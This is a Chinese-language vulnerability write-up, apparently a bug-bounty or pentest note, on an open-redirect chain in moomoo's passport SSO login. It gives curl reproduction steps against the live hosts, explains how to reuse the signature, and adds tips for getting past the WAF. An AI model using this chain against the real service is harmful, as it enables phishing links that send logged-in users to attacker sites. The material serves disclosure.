# moomoo passport SSO target 签名不绑路径 → 登录后跳转被改写（开放重定向链路化）

## 结论

`passport.moomoo.com/?target=<url>&type=login` 是各业务站（如 openaccount.sg.moomoo.com）
的 SSO 登录门，登录成功后按 `target` 跳回。它用 `broker_id_sig` 校验 target 合法性，
但**签名范围只有 `broker_id`，不含 path 与 query**。

后果：任何一次 `/setup-page/*` 匿名 302 里下发到 passport 的 `broker_id_sig` 都可复用，
只要保住 `broker_id`，`target` 的 path/query 可以随便改 —— 包括改成
`openaccount.sg.moomoo.com/setup-page/android-file-preview?url=<外站>` 这条开放重定向路由。
受害者从「官方 passport 登录页」正常登录，登录后被送到攻击者站点。

对照：直接拿外域当 target（`?target=http://evil/`）会被 passport 重置成
`https://www.moomoo.com/`，所以裸外域不可用，**必须借合法签名包装**。

关联条目（本条是它的上层利用，别重复打）：
`moomoo-openaccount-sg-android-file-preview-url-open-redirect` —— 底层 `url=` 开放重定向本身。

## 前置条件

- 步骤 1–3（取签名 + 改写）无需登录、无需 Cookie。
- 要观察「登录后最终 302」需要一个真实账号完成 passport 登录（本条未实测到这步）。
- 出口必须真实：`curl --noproxy '*'`。
- OOB/落地域名不要命中 EdgeOne WAF 关键词（`example.com` → 566 Waf Forbid；dnslog/oast/裸 IP 实测放行）。

## 复现步骤

### 1) 匿名白拿一份签名

```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://openaccount.sg.moomoo.com/setup-page/index'
```

实测：

```
HTTP/1.1 302 Found
Location: https://passport.moomoo.com/?target=https%3A%2F%2Fopenaccount.sg.moomoo.com%2Fsetup-page%2Findex%3Fbroker_id%3D1008%26broker_id_sig%3D<REDACTED>&type=login
```

解出 `target` 后得到 `broker_id=1008` 与 `broker_id_sig=<REDACTED>`。

### 2) 对照组：裸外域 target 被重置

```bash
curl -sS --noproxy '*' -A 'Mozilla/5.0' \
  'https://passport.moomoo.com/?target=http%3A%2F%2F<OOB>%2F&type=login&lang=en-us'
```

```
HTTP/1.1 200 OK
页面内：_params.target = 'https://www.moomoo.com/'
```

→ 排除「passport 无脑放行任意 target」。

### 3) 核心：复用同一签名改写 path+query

```bash
curl -sS --noproxy '*' -A 'Mozilla/5.0' \
  'https://passport.moomoo.com/?target=https%3A%2F%2Fopenaccount.sg.moomoo.com%2Fsetup-page%2Fandroid-file-preview%3Furl%3Dhttp%253A%252F%252F<OOB>%252F%2523%26broker_id%3D1008%26broker_id_sig%3D<REDACTED>&type=login&lang=en-us'
```

```
HTTP/1.1 200 OK
_params.target = 'https://openaccount.sg.moomoo.com/setup-page/android-file-preview?url=http%3A%2F%2F<OOB>%2F%23&broker_id=1008&broker_id_sig=<REDACTED>'
```

原样保留。再用**同一签名、未改路径**的 target（`/setup-page/index?...`）打一发，同样保留
→ 证明签名只校验 `broker_id`，不校验 path/query。

### 4) 底层重定向仍有效（链路末端）

```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://openaccount.sg.moomoo.com/setup-page/android-file-preview?url=http%3A%2F%2F<OOB>%2F%23'
```

```
HTTP/1.1 302 Found
Server: fgw_web_conn/1.2.0
Location: http://<OOB>/#&encrypted=undefined
Content-Length: 143
```

`#` 让追加的 `&encrypted=undefined` 变成 fragment，落地 URL 干净。

### 5) 收尾（未实测）

登录成功后 passport 应 302 到 `_params.target`，即上面的开放重定向路由，再 302 到 `<OOB>`。

## 判据

三条同时成立才算：

1. 同一 `broker_id_sig`，**改 path 和 query 后** passport 仍 200，且 `_params.target` 原样等于改动后的值；
2. 同一签名、未改路径的 target 也保留（排除偶然）；
3. 无签名 / 签名不匹配时 target 被重置为 `https://www.moomoo.com/`。

## 影响

攻击者无需登录即可构造一条「官方 passport 登录页」链接，受害者正常登录后被引导到外部站点；
配合钓鱼落地页可放大为凭据/会话收割入口。本次未观察到 target 跳转携带 token/uid 等凭据参数，
故定 medium 而非 high。需要一次真实登录才能看到最终落地，属于链路中最后一跳未闭环。

## 失败常见原因

| 现象 | 原因 |
|---|---|
| `_params.target` 变成 `https://www.moomoo.com/` | target 是裸外域，没挂合法签名的 moomoo 主机 |
| target 被重置 / 签名无效 | 改了 `broker_id`（签名绑的是它），或用了别次/过期签名 |
| passport 返回 502、Content-Length: 0 | 无 Cookie 时间歇 502；带 `Accept-Encoding: gzip` 更稳定 |
| 439 / WAF 拦截 | 跨区 Cookie 罐（如带 SG 站 `super_sig`/`p_login_uid`/`EGG_SESS`）触发，清 Cookie 复现 |
| 566 Waf Forbid | 落地域名命中 EdgeOne 关键词策略 |
| 302 不出现/被改写 | 走了本机或环境代理，加 `--noproxy '*'` |

## 产物

原始响应落盘：`app/data/sessions/conv-2883/`
（`p1.hdr`、`a1.hdr`、`a2.hdr`、`a3.hdr`、`gate2.hdr`、`sig_CTRL.html`、`sig_MOD.html`、`g_T1.html`、`g_T2.html`）。